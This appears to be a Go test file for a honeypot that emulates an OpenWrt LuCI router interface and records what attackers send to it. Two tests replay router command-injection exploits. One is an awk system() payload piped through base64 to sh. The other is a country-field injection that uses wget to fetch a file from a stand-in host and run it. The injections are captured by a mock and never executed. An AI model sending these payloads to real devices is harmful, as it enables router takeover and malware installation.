package luci

import (
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
)

func TestRespond(t *testing.T) {
	var ran []string
	run := func(method, user, _ string) (string, string) {
		ran = append(ran, method+" "+user)
		return "", ""
	}
	for _, tt := range []struct {
		method, path, body, want string
		status                   int
		ran                      []string
	}{
		{http.MethodGet, "/", "", "cgi-bin/luci/", http.StatusOK, nil},
		{http.MethodGet, "/luci-static/bootstrap/cascade.css", "", ".cbi-map", http.StatusOK, nil},
		{http.MethodGet, "/cgi-bin/luci", "", "Authorization Required", http.StatusForbidden, nil},
		{http.MethodPost, "/cgi-bin/luci/", "luci_username=admin&luci_password=x", "Invalid username", http.StatusForbidden, []string{"luci-login admin"}},
		{http.MethodGet, "/cgi-bin/luci/;stok=/locale?form=country", "", `"result":true`, http.StatusOK, []string{"openwrt-luci-locale root"}},
		{http.MethodGet, "/.env", "", "Not Found", http.StatusNotFound, nil},
	} {
		ran = nil
		r := httptest.NewRequest(tt.method, tt.path, strings.NewReader(tt.body))
		w := App{Hostname: "OpenWrt"}.Respond(r, []byte(tt.body), run)
		if w.Status != tt.status || !strings.Contains(string(w.Body), tt.want) || !slices.Equal(ran, tt.ran) {
			t.Errorf("%s %s = %d %.200q, ran %q", tt.method, tt.path, w.Status, w.Body, ran)
		}
	}
}

// TestWebAPIAwkInjection replays a set_wifi_client exploit seen in the wild:
// the command inside the awk system() call runs, and its output leads the
// body so the scanner finds its marker.
func TestWebAPIAwkInjection(t *testing.T) {
	var cmds []string
	run := func(method, user, cmd string) (string, string) {
		cmds = append(cmds, method+"|"+user+"|"+cmd)
		if cmd == "" {
			return "", ""
		}
		return "X27f44b73\n", ""
	}
	body := `{"operation":"set_wifi_client","macaddr":"1\" &&0; BEGIN{system(\"echo YT1YMjdm|base64 -d|sh\")} #"}`
	r := httptest.NewRequest(http.MethodPost, "/cgi-bin/webapi", strings.NewReader(body))
	w := App{Hostname: "OpenWrt"}.Respond(r, []byte(body), run)
	if want := "openwrt-webapi|root|echo YT1YMjdm|base64 -d|sh"; len(cmds) != 1 || cmds[0] != want {
		t.Errorf("ran %q, want %q", cmds, want)
	}
	if w.Status != http.StatusOK || !strings.HasPrefix(string(w.Body), "X27f44b73\n{\"code\":0") {
		t.Errorf("response = %d %q", w.Status, w.Body)
	}

	// A call without an injection is recorded but runs nothing.
	cmds = nil
	body = `{"operation":"set_wifi_client","macaddr":"aa:bb:cc:dd:ee:ff"}`
	r = httptest.NewRequest(http.MethodPost, "/cgi-bin/webapi", strings.NewReader(body))
	if w := (App{}).Respond(r, []byte(body), run); w.Status != http.StatusOK || len(cmds) != 1 || cmds[0] != "openwrt-webapi|root|" {
		t.Errorf("plain call = %d %q, ran %q", w.Status, w.Body, cmds)
	}

	// From inside the router, nothing runs.
	r = httptest.NewRequest(http.MethodPost, "/cgi-bin/webapi", strings.NewReader(body))
	if w := (App{}).Respond(r, []byte(body), nil); w.Status != http.StatusOK {
		t.Errorf("local call = %d", w.Status)
	}
}

func TestLocaleCommandInjection(t *testing.T) {
	var cmds []string
	run := func(method, user, cmd string) (string, string) {
		cmds = append(cmds, method+"|"+user+"|"+cmd)
		return "", ""
	}
	body := "operation=write&country=$(cd /tmp; wget http://198.51.100.9/m -O m; sh m)"
	r := httptest.NewRequest(http.MethodPost, "/cgi-bin/luci/;stok=/locale?form=country", strings.NewReader(body))
	r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	w := App{Hostname: "OpenWrt"}.Respond(r, []byte(body), run)
	if w.Status != http.StatusOK || !strings.Contains(string(w.Body), `"result":true`) {
		t.Fatalf("response = %d %q", w.Status, w.Body)
	}
	if want := "openwrt-luci-locale|root|cd /tmp; wget http://198.51.100.9/m -O m; sh m"; len(cmds) != 1 || cmds[0] != want {
		t.Errorf("cmds = %q, want %q", cmds, want)
	}
}
